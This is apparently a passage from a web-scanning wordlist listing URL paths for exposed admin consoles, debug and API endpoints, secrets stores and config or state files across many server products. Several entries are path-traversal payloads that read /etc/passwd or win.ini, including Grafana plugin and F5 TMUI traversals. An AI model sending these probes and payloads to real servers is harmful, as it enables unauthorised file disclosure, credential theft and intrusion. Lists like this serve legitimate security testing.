  "api/v2/dashboards",
  "api/v2/health",
  "api/v2/hosts/",
  "api/v2/inventories/",
  "api/v2/job_templates/",
  "api/v2/jobs/",
  "api/v2/login",
  "api/v2/me/",
  "api/v2/organizations/",
  "api/v2/orgs",
  "api/v2/ping/",
  "api/v2/projects/",
  "api/v2/query",
  "api/v2/ready",
  "api/v2/settings/all/",
  "api/v2/settings/authentication/",
  "api/v2/settings/ldap/",
  "api/v2/settings/saml/",
  "api/v2/setup",
  "api/v2/tasks",
  "api/v2/teams/",
  "api/v2/templates",
  "api/v2/tokens/",
  "api/v2/user/apps/appDefinitions",
  "api/v2/user/system/info",
  "api/v2/user/system/loadbalancerinfo",
  "api/v2/user/system/nodes",
  "api/v2/user/system/versioninfo",
  "api/v2/users",
  "api/v2/users/",
  "api/v2/workspaces",
  "api/v2/write",
  "api/v3/admin/system/",
  "api/v3/core/applications/",
  "api/v3/core/tokens/",
  "api/v3/core/users/",
  "api/v3/flows/instances/",
  "api/v4/audits",
  "api/v4/channels",
  "api/v4/commands",
  "api/v4/config",
  "api/v4/config/client?format=old",
  "api/v4/groups",
  "api/v4/license/client?format=old",
  "api/v4/logs",
  "api/v4/oauth/apps",
  "api/v4/plugins/installed",
  "api/v4/projects",
  "api/v4/saml/metadata",
  "api/v4/system/ping",
  "api/v4/teams",
  "api/v4/users",
  "api/v4/users/stats",
  "api/v4/webhooks/incoming",
  "api/v4/webhooks/outgoing",
  "api/version",
  "api/vhosts",
  "api/virtualization/clusters/",
  "api/virtualization/virtual-machines/",
  "api/webservices/list",
  "api2/json/access/acl",
  "api2/json/access/domains",
  "api2/json/access/roles",
  "api2/json/access/ticket",
  "api2/json/access/users",
  "api2/json/cluster/config",
  "api2/json/cluster/config/nodes",
  "api2/json/cluster/resources",
  "api2/json/cluster/status",
  "api2/json/cluster/tasks",
  "api2/json/nodes",
  "api2/json/nodes/localhost/lxc",
  "api2/json/nodes/localhost/network",
  "api2/json/nodes/localhost/qemu",
  "api2/json/nodes/localhost/services",
  "api2/json/nodes/localhost/status",
  "api2/json/nodes/localhost/storage",
  "api2/json/nodes/localhost/syslog",
  "api2/json/version",
  "apis/apiextensions.k8s.io/v1/customresourcedefinitions",
  "apis/apps/v1/daemonsets",
  "apis/apps/v1/deployments",
  "apis/apps/v1/statefulsets",
  "apis/argoproj.io/v1alpha1/rollouts",
  "apis/batch/v1/cronjobs",
  "apis/batch/v1/jobs",
  "apis/chaos-mesh.org/v1alpha1/networkchaos",
  "apis/chaos-mesh.org/v1alpha1/podchaos",
  "apis/eventing.knative.dev/v1/brokers",
  "apis/eventing.knative.dev/v1/triggers",
  "apis/flagger.app/v1beta1/canaries",
  "apis/keda.sh/v1alpha1/scaledobjects",
  "apis/litmuschaos.io/v1alpha1/chaosengines",
  "apis/networking.k8s.io/v1/ingresses",
  "apis/networking.k8s.io/v1/networkpolicies",
  "apis/rbac.authorization.k8s.io/v1/clusterrolebindings",
  "apis/rbac.authorization.k8s.io/v1/clusterroles",
  "apis/serving.knative.dev/v1/services",
  "apis/tekton.dev/v1/pipelineruns",
  "apis/tekton.dev/v1/taskruns",
  "apisix/admin/consumers",
  "apisix/admin/global_rules",
  "apisix/admin/plugins/list",
  "apisix/admin/routes",
  "apisix/admin/secrets",
  "apisix/admin/services",
  "apisix/admin/ssl",
  "apisix/admin/upstreams",
  "apisix/control/v1/healthcheck",
  "apisix/control/v1/schema",
  "apisix/prometheus/metrics",
  "apisix/status",
  "apollo/signin",
  "app/kibana",
  "app/rest/agents",
  "app/rest/builds",
  "app/rest/buildTypes",
  "app/rest/projects",
  "app/rest/server",
  "app/rest/users",
  "app/rest/vcs-roots",
  "app/setup-wizard",
  "appsettings.json",
  "appsmith/",
  "arena/",
  "argocd/api/v1/account",
  "argocd/api/v1/applications",
  "argocd/api/v1/certificates",
  "argocd/api/v1/clusters",
  "argocd/api/v1/projects",
  "argocd/api/v1/repositories",
  "argocd/api/v1/session",
  "argocd/api/v1/settings",
  "argocd/api/version",
  "artifactory/api/build",
  "artifactory/api/repositories",
  "artifactory/api/search/artifact",
  "artifactory/api/security/apiKey",
  "artifactory/api/security/groups",
  "artifactory/api/security/permissions",
  "artifactory/api/security/token",
  "artifactory/api/security/users",
  "artifactory/api/storageinfo",
  "artifactory/api/system/configuration",
  "artifactory/api/system/ping",
  "artifactory/api/system/version",
  "asynqmon/api/queues",
  "asynqmon/api/redis-info",
  "attach",
  "attributes/restSearch",
  "auth_keys/index",
  "auth/admin/master/console/",
  "auth/login",
  "auth/realms/master/account",
  "auth/realms/master/clients-registrations/openid-connect",
  "auth/realms/master/protocol/openid-connect/certs",
  "auth/realms/master/protocol/openid-connect/token",
  "auth/v1/admin/users",
  "auth/v1/settings",
  "authentik/api/v3/",
  "autodiscover/",
  "avo/",
  "avo/dashboards",
  "avo/resources",
  "backend.tf",
  "backstage/api/catalog/entities",
  "backup.sh",
  "backup.tar.gz",
  "bamboo/rest/api/latest/currentUser",
  "bamboo/rest/api/latest/plan",
  "bamboo/rest/api/latest/project",
  "bamboo/rest/api/latest/result",
  "bamboo/rest/api/latest/server",
  "bin/querybuilder.json",
  "blazer/queries",
  "broadcasting/auth",
  "build.gradle",
  "bun.lockb",
  "bundles/kibana.style.css",
  "cachet/api/v1/components",
  "cachet/api/v1/incidents",
  "cachet/api/v1/ping",
  "cachet/api/v1/version",
  "cachet/dashboard",
  "cacti/",
  "camunda/api/engine/engine/default/",
  "camunda/api/engine/engine/default/deployment",
  "camunda/api/engine/engine/default/process-definition",
  "camunda/api/engine/engine/default/user",
  "caprover-definition.json",
  "Cargo.toml",
  "cart.json",
  "cdk.json",
  "cdk.out/",
  "certificates",
  "CFIDE/administrator/",
  "CFIDE/administrator/images/background.jpg",
  "cfide/administrator/images/componentutilslogin.jpg",
  "chain/invoke",
  "chain/playground/",
  "Chart.lock",
  "Chart.yaml",
  "chroma/api/v1/collections",
  "chroma/api/v1/heartbeat",
  "clockwork/app",
  "clockwork/latest",
  "cloudfoundryapplication",
  "cluster/config",
  "cluster/healthcheck",
  "cluster/nodes",
  "cluster/status",
  "clustering/data-planes",
  "clustering/status",
  "cobbler_api",
  "cockpit/",
  "code-server/",
  "compactor/ring",
  "composer.lock",
  "concourse/api/v1/info",
  "concourse/api/v1/pipelines",
  "concourse/api/v1/teams",
  "concourse/api/v1/workers",
  "conduit/conduit.ping",
  "conduit/maniphest.search",
  "conduit/repository.search",
  "conduit/user.whoami",
  "config_dump",
  "config_dump?include_eds",
  "config.inc.php",
  "config.js",
  "config.json",
  "config.yaml",
  "config.yml",
  "configs",
  "configuration.php",
  "configz",
  "connector-plugins",
  "connectors",
  "connectors/",
  "console/api/api-keys",
  "console/api/apps",
  "console/api/datasets",
  "console/api/login",
  "console/api/members",
  "console/api/models/model-provider",
  "console/api/setup",
  "console/api/workspaces/current",
  "consul/",
  "consumers",
  "containerLogs",
  "containers/json?all=true",
  "content..json",
  "content.json",
  "content/dam/",
  "contention",
  "controlz",
  "cookbooks",
  "couchdb",
  "coverband/",
  "coverband/json",
  "crowd/console/",
  "crowd/plugins/servlet/exp",
  "crx/de/index.jsp",
  "crx/explorer/browser/index.jsp",
  "crx/packmgr/index.jsp",
  "dagit/",
  "dagit/graphql",
  "dagster/graphql",
  "dapr/config",
  "dashboard/",
  "dashboard/phoenix/live_dashboard",
  "data.sql",
  "db/data/",
  "db/manage/",
  "debug.log",
  "debug/authorizationz",
  "debug/caroots",
  "debug/config_dump",
  "debug/configz",
  "debug/connections",
  "debug/endpointz",
  "debug/featurez",
  "debug/meshconfig",
  "debug/pipelinez",
  "debug/pprof",
  "debug/pprof/cmdline",
  "debug/pprof/goroutine",
  "debug/pprof/heap",
  "debug/pprof/profile",
  "debug/pprof/symbol",
  "debug/pprof/trace",
  "debug/registryz",
  "debug/rpcz",
  "debug/sdsz",
  "debug/syncz",
  "debug/tracez",
  "debug/vars",
  "decoders",
  "derp",
  "derp/latency-check",
  "descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript",
  "DesktopModules/",
  "dev/mailbox",
  "devtunnels/",
  "dex/.well-known/openid-configuration",
  "dex/auth",
  "dex/keys",
  "dex/token",
  "directus/collections",
  "directus/fields",
  "directus/server/health",
  "directus/server/info",
  "directus/users",
  "distributor/ring",
  "djdt/",
  "docker-compose-dev.yml",
  "docker-compose.dev.yml",
  "docker-compose.override.yml",
  "docker-compose.prod.yml",
  "docker-compose.production.yml",
  "docker-compose.staging.yml",
  "Dockerrun.aws.json",
  "domcfg.nsf",
  "drizzle-studio/",
  "drone/api/repos",
  "drone/api/user",
  "druid/coordinator/v1/metadata/datasources",
  "druid/datasource.html",
  "druid/index.html",
  "druid/sql.html",
  "druid/wall/",
  "druid/weburi.html",
  "dubbo-admin/",
  "Earthfile",
  "ecp/",
  "elmah.axd",
  "emqx/api/v5/",
  "emqx/dashboard/",
  "engine-rest/engine/default/process-definition",
  "engine-rest/engine/default/user",
  "env",
  "error.log",
  "etc/clientlibs/",
  "etc/designs",
  "etc/packages",
  "eureka/apps",
  "events/index",
  "events/restSearch",
  "ews/",
  "examples/jsp/index.html",
  "examples/servlets/index.html",
  "examples/websocket/index.xhtml",
  "exec",
  "explore/organizations",
  "explore/repos",
  "explore/users",
  "explorer",
  "feeds/index",
  "filebrowser/api/login",
  "filebrowser/api/settings",
  "filebrowser/api/users",
  "flagsmith/api/v1/environments/",
  "flagsmith/api/v1/flags/",
  "flagsmith/api/v1/projects/",
  "flink/v1/config",
  "flink/v1/jobmanager/config",
  "flink/v1/jobs",
  "flink/v1/overview",
  "flink/v1/taskmanagers",
  "flipper/features",
  "flowable-admin/app/rest/server-configs",
  "flowable-rest/service/management/engine",
  "flower/api/tasks",
  "flower/api/workers",
  "flowise/api/v1/apikey",
  "flowise/api/v1/assistants",
  "flowise/api/v1/chatflows",
  "flowise/api/v1/credentials",
  "flowise/api/v1/tools",
  "flowise/api/v1/variables",
  "fluent-bit/api/v1/health",
  "fluent-bit/api/v1/metrics",
  "fly.toml",
  "frpc/api/status",
  "frps/api/proxy",
  "frps/api/serverinfo",
  "functions/v1/",
  "galaxies/index",
  "gate/applications",
  "gate/auth/user",
  "gate/credentials",
  "gate/health",
  "gate/pipelines",
  "gate/version",
  "gatus/api/v1/endpoints",
  "gatus/api/v1/endpoints/statuses",
  "Gemfile",
  "gerrit/accounts/self",
  "gerrit/changes/",
  "gerrit/config/server/info",
  "gerrit/config/server/version",
  "gerrit/groups/",
  "gerrit/projects/",
  "ghost/#/setup",
  "ghost/#/signin",
  "ghost/api/admin/config/",
  "ghost/api/admin/integrations/",
  "ghost/api/admin/members/",
  "ghost/api/admin/posts/",
  "ghost/api/admin/settings/",
  "ghost/api/admin/site/",
  "ghost/api/admin/users/",
  "ghost/api/content/posts/",
  "ghost/api/content/settings/",
  "gii",
  "go.mod",
  "go.sum",
  "go/api/admin/pipelines",
  "go/api/agents",
  "go/api/config/server",
  "go/api/pipelines",
  "go/api/server_health_messages",
  "go/api/support",
  "go/api/users",
  "good_job/cron_entries",
  "good_job/jobs",
  "grafana/api/admin/settings",
  "grafana/api/admin/stats",
  "grafana/api/alerting/",
  "grafana/api/annotations",
  "grafana/api/dashboards",
  "grafana/api/datasources",
  "grafana/api/org",
  "grafana/api/search",
  "grafana/api/serviceaccounts",
  "grafana/api/users",
  "graphql-console",
  "graphql-devtools",
  "graphql-explorer",
  "graphql-playground",
  "graphql.php",
  "graphql/graphql",
  "graphql/graphql-playground",
  "graphql/schema.json",
  "graphql/schema.xml",
  "graphql/schema.yaml",
  "graphql/v1",
  "graylog/",
  "growthbook/api/experiments",
  "growthbook/api/features",
  "grpc.health.v1.Health/Check",
  "grpc.reflection.v1.ServerReflection/ServerReflectionInfo",
  "hangfire",
  "haproxy?stats",
  "hazelcast-mancenter/",
  "hazelcast/health",
  "hazelcast/rest/cluster",
  "heapdump",
  "helmfile.yaml",
  "hook",
  "horizon",
  "host-manager/html",
  "hot_restart_version",
  "hub/api/users",
  "hub/signup",
  "hubble/v1/flows",
  "hubble/v1/nodes",
  "hubble/v1/status",
  "hydra/.well-known/openid-configuration",
  "hydra/clients",
  "hydra/health/ready",
  "i.php",
  "if/flow/default-authentication-flow/",
  "ignite?cmd=top",
  "ignite?cmd=version",
  "images/json",
  "ingester/ring",
  "inspect/http",
  "interactive/docs",
  "invoker/JMXInvokerServlet",
  "ipa/session/login_password",
  "ipa/ui/",
  "jaeger/api/dependencies",
  "jaeger/api/services",
  "jaeger/api/traces",
  "jaeger/search",
  "jenkins/credentials/store/system/domain/_/",
  "jenkins/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript",
  "jenkins/env-vars.html",
  "jenkins/script",
  "jira/secure/Dashboard.jspa",
  "jkstatus",
  "jkstatus/",
  "jmx-console/",
  "jobs/",
  "jolokia",
  "jsz",
  "jupyter/api/contents",
  "jupyter/api/kernels",
  "jupyter/api/sessions",
  "jupyter/api/terminals",
  "jupyter/tree",
  "jupyterhub/hub/api",
  "jupyterhub/hub/signup",
  "kafdrop/",
  "kafka-ui/api/clusters",
  "kafka/v3/clusters",
  "kafka/v3/clusters/-/brokers",
  "kafka/v3/clusters/-/consumer-groups",
  "kafka/v3/clusters/-/topics",
  "keto/relation-tuples",
  "key-auths",
  "keys",
  "keys/",
  "kibana/api/saved_objects",
  "kibana/api/status",
  "kibana/app/kibana",
  "kratos/admin/identities",
  "kratos/health/ready",
  "kratos/self-service/",
  "kubeflow/jupyter/",
  "kubeflow/pipeline/",
  "kubeflow/pipeline/apis/v1beta1/pipelines",
  "kubeflow/pipeline/apis/v1beta1/runs",
  "kustomization.yaml",
  "label-studio/api/projects",
  "label-studio/api/tasks",
  "label-studio/user/signup",
  "langflow/api/v1/",
  "langgraph/assistants",
  "langgraph/runs",
  "langgraph/threads",
  "langserve/batch",
  "langserve/input_schema",
  "langserve/invoke",
  "langserve/output_schema",
  "langserve/playground/",
  "langserve/stream",
  "laravel-websockets/api/statistics",
  "letter_opener",
  "libs/granite/core/content/login.html",
  "listeners?format=json",
  "litellm/health",
  "litellm/key/generate",
  "litellm/key/info",
  "litellm/models",
  "litellm/spend/logs",
  "litellm/team/list",
  "litellm/test",
  "litellm/user/info",
  "live_dashboard",
  "live_dashboard/applications",
  "live_dashboard/home",
  "live_dashboard/metrics",
  "live_dashboard/request_logger",
  "livewire/livewire.js",
  "livewire/update",
  "localapi/v0/bugreport",
  "localapi/v0/goroutines",
  "localapi/v0/metrics",
  "localapi/v0/prefs",
  "localapi/v0/status",
  "localapi/v0/whois",
  "log-viewer",
  "log/access.log",
  "log/error.log",
  "logging",
  "login.jsp",
  "login.php",
  "logon/LogonPoint/custom.html",
  "logon/LogonPoint/index.html",
  "logs/",
  "logs/access.log",
  "logs/error.log",
  "loki/api/v1/labels",
  "loki/api/v1/query",
  "loki/api/v1/rules",
  "loki/api/v1/series",
  "loki/api/v1/tail",
  "loki/config",
  "loki/ready",
  "luigi/api/task_list",
  "luigi/api/worker_list",
  "magnolia/",
  "main.tf",
  "manager/configuration",
  "manager/html",
  "manager/info",
  "manager/logs",
  "manager/logs/summary",
  "manager/stats",
  "manager/status",
  "mapi/nspi",
  "mappings",
  "matomo/index.php?module=API&method=API.getMatomoVersion",
  "memberlist",
  "memory",
  "metrics/cadvisor",
  "metrics/probes",
  "metrics/resource",
  "mgmt/shared/appsvcs/declare",
  "mgmt/shared/appsvcs/info",
  "mgmt/shared/authn/login",
  "mgmt/shared/authz/tokens",
  "mgmt/shared/declarative-onboarding/info",
  "mgmt/shared/telemetry/info",
  "mgmt/tm/asm/policies",
  "mgmt/tm/auth/user",
  "mgmt/tm/cm/device",
  "mgmt/tm/cm/sync-status",
  "mgmt/tm/ltm/node",
  "mgmt/tm/ltm/pool",
  "mgmt/tm/ltm/virtual",
  "mgmt/tm/net/interface",
  "mgmt/tm/net/self",
  "mgmt/tm/net/vlan",
  "mgmt/tm/sys/cpu",
  "mgmt/tm/sys/global-settings",
  "mgmt/tm/sys/hardware",
  "mgmt/tm/sys/license",
  "mgmt/tm/sys/memory",
  "mgmt/tm/sys/provision",
  "mgmt/tm/sys/ready",
  "mgmt/tm/sys/version",
  "mimir/api/v1/",
  "mimir/config",
  "mimir/ready",
  "mini-profiler-resources/flamegraph",
  "mini-profiler-resources/results",
  "minio/health/cluster",
  "minio/health/live",
  "minio/health/ready",
  "minio/metrics/v3/cluster/health",
  "minio/metrics/v3/system/drive",
  "minions",
  "minions/",
  "mint.json",
  "misp/",
  "mission_control/jobs",
  "mission_control/jobs/queues",
  "mlflow/api/2.0/mlflow/artifacts/list",
  "mlflow/api/2.0/mlflow/experiments/list",
  "mlflow/api/2.0/mlflow/registered-models/list",
  "mlflow/api/2.0/mlflow/runs/search",
  "mongo-express/",
  "mrtg/",
  "mutate",
  "mysql/admin/",
  "n8n/",
  "nacos/actuator",
  "nacos/actuator/env",
  "nacos/v1/auth/permissions?pageNo=1&pageSize=9",
  "nacos/v1/auth/roles?pageNo=1&pageSize=9",
  "nacos/v1/auth/users?pageNo=1&pageSize=9",
  "nacos/v1/console/namespaces",
  "nacos/v1/console/server/state",
  "nacos/v1/cs/configs?dataId=&group=&tenant=&search=accurate",
  "nacos/v1/cs/configs?search=blur&dataId=&group=&tenant=",
  "nacos/v1/ns/operator/servers",
  "nacos/v1/ns/service/list?pageNo=1&pageSize=100",
  "nacos/v2/cs/config?dataId=&group=&namespaceId=",
  "nacos/v2/ns/service/list?pageNo=1&pageSize=100",
  "nagios",
  "names.nsf",
  "netdata/api/v1/alarm_log",
  "netdata/api/v1/alarms",
  "netdata/api/v1/charts",
  "netdata/api/v1/data",
  "netdata/api/v1/info",
  "netlify.toml",
  "networks",
  "nextcloud/ocs/v2.php/cloud/capabilities",
  "nextcloud/ocs/v2.php/cloud/users",
  "nextcloud/status.php",
  "nginx_status",
  "nifi-api/controller/config",
  "nifi-api/flow/about",
  "nifi-api/flow/process-groups/root",
  "nifi-api/flow/status",
  "nifi-api/resources",
  "nifi-api/system-diagnostics",
  "nifi-api/tenants/users",
  "nitro/v1/config",
  "nitro/v1/config/csvserver",
  "nitro/v1/config/lbvserver",
  "nitro/v1/config/login",
  "nitro/v1/config/nsconfig",
  "nitro/v1/config/nsversion",
  "nitro/v1/config/sslcertkey",
  "nitro/v1/config/systemuser",
  "nitro/v1/stat",
  "nitro/v1/stat/lbvserver",
  "nitro/v1/stat/system",
  "nodes",
  "nova",
  "nuxeo/",
  "oab/",
  "oauth2/callback",
  "oauth2/sign_in",
  "oauth2/userinfo",
  "ollama/api/chat",
  "ollama/api/generate",
  "ollama/api/show",
  "ollama/api/tags",
  "opcache",
  "opcache-status/",
  "openapi.yaml",
  "opensearch-dashboards/api/status",
  "opentofu.tfstate",
  "organisations/index",
  "organizations",
  "Orion",
  "outputs.tf",
  "owa/",
  "owa/auth/logon.aspx",
  "payload/",
  "pgadmin",
  "pgadmin/login",
  "pghero/connections",
  "pghero/queries",
  "pghero/space",
  "php_info.php",
  "phpmyadmin/",
  "phpMyAdmin/",
  "phppgadmin",
  "Pipfile",
  "plausible/api/v1/stats/",
  "play",
  "playground",
  "plugins/servlet/gadgets/makeRequest",
  "pma/",
  "pnpm-lock.yaml",
  "pods",
  "podSandboxStatus",
  "pom.xml",
  "portainer/",
  "portainer/api/endpoints",
  "portainer/api/registries",
  "portainer/api/settings",
  "portainer/api/stacks",
  "portainer/api/status",
  "portainer/api/users",
  "portForward",
  "pp",
  "pp=env",
  "pp=flamegraph",
  "pp=help",
  "prefect/api/admin/settings",
  "prefect/api/admin/version",
  "prefect/api/deployments",
  "prefect/api/flow_runs",
  "prefect/api/flows",
  "prefect/api/work_pools",
  "Procfile",
  "products.json",
  "prometheus/api/v1/alerts",
  "prometheus/api/v1/label/__name__/values",
  "prometheus/api/v1/query",
  "prometheus/api/v1/rules",
  "prometheus/api/v1/status/config",
  "prometheus/api/v1/status/flags",
  "prometheus/api/v1/status/runtimeinfo",
  "prometheus/api/v1/targets",
  "prometheus/config",
  "prometheus/graph",
  "prometheus/targets",
  "prtg",
  "public/plugins/alertlist/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd",
  "public/plugins/dashboard/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd",
  "public/plugins/prometheus/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd",
  "pulse",
  "puppetdb/pdb/meta/v1/version",
  "puppetdb/pdb/query/v4/facts",
  "puppetdb/pdb/query/v4/nodes",
  "puppetdb/pdb/query/v4/resources",
  "pyproject.toml",
  "pyroscope/api/apps",
  "pyroscope/render",
  "q/arc/beans",
  "q/dev",
  "q/dev-ui",
  "q/dev-ui/",
  "q/health",
  "q/health/live",
  "q/health/ready",
  "q/metrics",
  "q/openapi",
  "q/swagger-ui",
  "qdrant/cluster",
  "qdrant/collections",
  "qdrant/dashboard/",
  "qdrant/telemetry",
  "query",
  "query-api",
  "query-explorer",
  "query?q=SHOW+DATABASES",
  "rails/db",
  "rails/info",
  "rails/info/properties",
  "rails/info/routes",
  "rails/mailers",
  "ray/api/actors",
  "ray/api/cluster_status",
  "ray/api/jobs/",
  "ray/api/nodes",
  "ray/api/serve/applications/",
  "ray/dashboard/",
  "realms/master/.well-known/openid-configuration",
  "realtime/v1/",
  "redis-commander/",
  "redisinsight/",
  "redoc",
  "remote.php/dav/",
  "remote/login",
  "requirements.txt",
  "rest/active-workflows",
  "rest/api/1.0/admin/groups",
  "rest/api/1.0/admin/users",
  "rest/api/1.0/application-properties",
  "rest/api/1.0/projects",
  "rest/api/1.0/repos",
  "rest/api/1.0/users",
  "rest/api/2/dashboard",
  "rest/api/2/dashboard?maxResults=100",
  "rest/api/2/project",
  "rest/api/2/project?maxResults=100",
  "rest/api/2/serverInfo",
  "rest/api/content",
  "rest/api/latest/groupuserpicker",
  "rest/api/latest/serverInfo",
  "rest/api/space",
  "rest/api/user/current",
  "rest/audit",
  "rest/credentials",
  "rest/executions",
  "rest/license",
  "rest/login",
  "rest/me",
  "rest/nodes",
  "rest/settings",
  "rest/source-control/preferences",
  "rest/ssh/1.0/keys",
  "rest/tags",
  "rest/users",
  "rest/v1/",
  "rest/V1/integration/admin/token",
  "rest/V1/products",
  "rest/V1/store/storeConfigs",
  "rest/V1/store/storeViews",
  "rest/variables",
  "rest/workflows",
  "roles/index",
  "routes",
  "rules",
  "run",
  "runningpods",
  "runtime",
  "s/login",
  "samconfig.toml",
  "sanctum/csrf-cookie",
  "sap/bc/gui/sap/its/webgui",
  "sap/hana/xs/formLogin/login.html",
  "schemas",
  "scopez",
  "scriptText",
  "seafile/api2/",
  "secrets",
  "secure/ConfigurePortalPages!default.jspa?view=popular",
  "secure/ContactAdministrators!default.jspa",
  "secure/Dashboard.jspa",
  "secure/ManageFilters.jspa",
  "secure/popups/UserPickerBrowser.jspa",
  "secure/QueryComponent!Default.jspa",
  "secure/ViewUserHover.jspa",
  "security/config",
  "security/policies",
  "security/roles",
  "security/rules",
  "security/user/authenticate",
  "security/users",
  "sentinel/dashboard/",
  "sentry/api/0/organizations/",
  "server_info",
  "server-status?auto",
  "serverless.yml",
  "servers/getVersion",
  "servers/getWorkers",
  "servers/index",
  "servers/serverSettings",
  "service-registry/instances",
  "service?Wsdl",
  "service/metrics/data",
  "service/metrics/healthcheck",
  "service/rest/v1/assets",
  "service/rest/v1/blobstores",
  "service/rest/v1/components",
  "service/rest/v1/repositories",
  "service/rest/v1/script",
  "service/rest/v1/search",
  "service/rest/v1/security/anonymous",
  "service/rest/v1/security/realms/active",
  "service/rest/v1/security/roles",
  "service/rest/v1/security/users",
  "service/rest/v1/status",
  "service/rest/v1/tasks",
  "setup.php",
  "setup.py",
  "sharing_groups/index",
  "sidekiq",
  "signoz/",
  "signoz/api/v1/",
  "silk/",
  "site.sql",
  "sitecore/login",
  "skaffold.yaml",
  "sky/login",
  "snis",
  "solr/",
  "solr/admin/",
  "solr/admin/cores",
  "spark/api/v1/applications",
  "spark/history/",
  "squid-internal-mgr",
  "squid-internal-mgr/active_requests",
  "squid-internal-mgr/config",
  "squid-internal-mgr/info",
  "static/..%5c..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd",
  "static/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini",
  "stats?format=json",
  "stats?format=prometheus",
  "status.json",
  "statusz",
  "storage/logs/laravel.log",
  "storage/v1/bucket",
  "store-gateway/ring",
  "storybook-static/",
  "storybook-static/stories.json",
  "storybook/",
  "storybook/iframe.html",
  "storybook/stories.json",
  "stub_status",
  "subjects",
  "supabase/config.toml",
  "superset/api/v1/chart/",
  "superset/api/v1/dashboard/",
  "superset/api/v1/database/",
  "superset/health",
  "swagger",
  "swagger-resources",
  "swagger-ui/",
  "swagger-ui/index.html",
  "swagger-ui/oauth2-redirect.html",
  "swagger.yaml",
  "swagger/doc.json",
  "swagger/index.html",
  "swagger/swagger-ui.html",
  "swagger/v1/swagger.json",
  "swagger/v1/swagger.json/",
  "swagger/v1/swagger.yaml",
  "swagger/v2/swagger.json",
  "swagger/v2/swagger.yaml",
  "swarm",
  "system/alert",
  "system/console",
  "system/console/bundles",
  "system/console/configMgr",
  "system/console/status-Bundlelist.txt",
  "system/df",
  "system/function/",
  "system/functions",
  "system/info",
  "system/namespaces",
  "system/providers",
  "system/secrets",
  "system/sling/cqform/defaultlogin.html",
  "tags/index",
  "tasks",
  "teamcity/app/rest/debug/database/tables",
  "teamcity/app/rest/debug/jvm",
  "teamcity/app/rest/debug/processes",
  "teamcity/app/rest/debug/threads",
  "teamcity/app/rest/debug/values/internal/environmentVariables",
  "teamcity/app/rest/debug/values/internal/properties",
  "teamcity/app/rest/server/licensingData",
  "teamcity/app/rest/server/plugins",
  "teamcity/guestAuth/app/rest/agents",
  "teamcity/guestAuth/app/rest/builds",
  "teamcity/guestAuth/app/rest/projects",
  "teamcity/guestAuth/app/rest/server",
  "teamcity/guestAuth/app/rest/users",
  "tekton-dashboard/",
  "Telerik.Web.UI.DialogHandler.aspx",
  "Telerik.Web.UI.WebResource.axd?type=rau",
  "telescope",
  "telescope/requests",
  "tempo/api/search",
  "tempo/api/traces/",
  "tempo/config",
  "tempo/status",
  "temporal/api/v1/namespaces",
  "temporal/api/v1/namespaces/default/workflows",
  "terraform.auto.tfvars",
  "terraform.tfstate",
  "terraform.tfstate.backup",
  "terraform.tfvars",
  "terragrunt.hcl",
  "test/pathtraversal/master/..%252f..%252f..%252f..%252f../etc/passwd",
  "thanos/api/v1/stores",
  "tmui/login.jsp",
  "tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp",
  "tmui/tmui/login/welcome.jsp",
  "topics",
  "trace",
  "tyk/apis",
  "tyk/keys",
  "tyk/policies",
  "ui/vault/",
  "umami/api/auth/login",
  "umami/api/websites",
  "umbraco",
  "unleash/api/admin/features",
  "unleash/api/admin/state/export",
  "unleash/api/client/features",
  "upstreams",
  "user/login",
  "user/sign_up",
  "users/index",
  "v1.0/actors",
  "v1.0/bindings",
  "v1.0/configuration",
  "v1.0/invoke",
  "v1.0/metadata",
  "v1.0/publish",
  "v1.0/secrets",
  "v1.0/state",
  "v1.40/configs",
  "v1.40/containers/json",
  "v1.40/images/json",
  "v1.40/secrets",
  "v1.40/swarm",
  "v1/.well-known/live",
  "v1/.well-known/ready",
  "v1/account",
  "v1/account/sessions",
  "v1/acl/policies",
  "v1/acl/tokens",
  "v1/agent/checks",
  "v1/agent/members",
  "v1/agent/self",
  "v1/agent/services",
  "v1/allocations",
  "v1/altair",
  "v1/auth-methods",
  "v1/auth/token/lookup-self",
  "v1/catalog/datacenters",
  "v1/catalog/nodes",
  "v1/catalog/services",
  "v1/chat-messages",
  "v1/chat/completions",
  "v1/client",
  "v1/completion-messages",
  "v1/completions",
  "v1/connect/ca/roots",
  "v1/console/variables",
  "v1/databases",
  "v1/datasets",
  "v1/debuginfo",
  "v1/deployments",
  "v1/embeddings",
  "v1/endpoint",
  "v1/environment",
  "v1/explorer",
  "v1/functions",
  "v1/graphiql",
  "v1/graphql",
  "v1/health/cache",
  "v1/health/db",
  "v1/health/queue",
  "v1/health/service/",
  "v1/health/storage/local",
  "v1/health/version",
  "v1/identity",
  "v1/identity/entity/id",
  "v1/internal/ui/services",
  "v1/ipam",
  "v1/jobs",
  "v1/kv/",
  "v1/longhorn/nodes",
  "v1/longhorn/settings",
  "v1/longhorn/volumes",
  "v1/meta",
  "v1/metadata",
  "v1/models",
  "v1/nodes",
  "v1/objects",
  "v1/playground",
  "v1/policy",
  "v1/projects",
  "v1/query",
  "v1/schema",
  "v1/scopes",
  "v1/secret/data/",
  "v1/service",
  "v1/sessions",
  "v1/status/leader",
  "v1/status/peers",
  "v1/storage/buckets",
  "v1/subscriptions",
  "v1/sys/auth",
  "v1/sys/config/state/sanitized",
  "v1/sys/health",
  "v1/sys/host-info",
  "v1/sys/internal/counters/tokens",
  "v1/sys/internal/ui/mounts",
  "v1/sys/mounts",
  "v1/sys/policies/acl",
  "v1/sys/seal-status",
  "v1/sys/storage/raft/autopilot/state",
  "v1/system/gc",
  "v1/targets",
  "v1/teams",
  "v1/users",
  "v1/webapi/ping",
  "v1/webapi/sessions",
  "v1/webapi/sites",
  "v1/webapi/sites/local/events",
  "v1/webapi/sites/local/namespaces/default/nodes",
  "v1/webapi/users",
  "v1alpha1/config",
  "v2/",
  "v2/_catalog",
  "v2/graphql",
  "v2/health/live",
  "v2/health/ready",
  "v2/keys/registry",
  "v2/keys/registry/secrets",
  "v2/machines",
  "v2/models",
  "v2/repository/index",
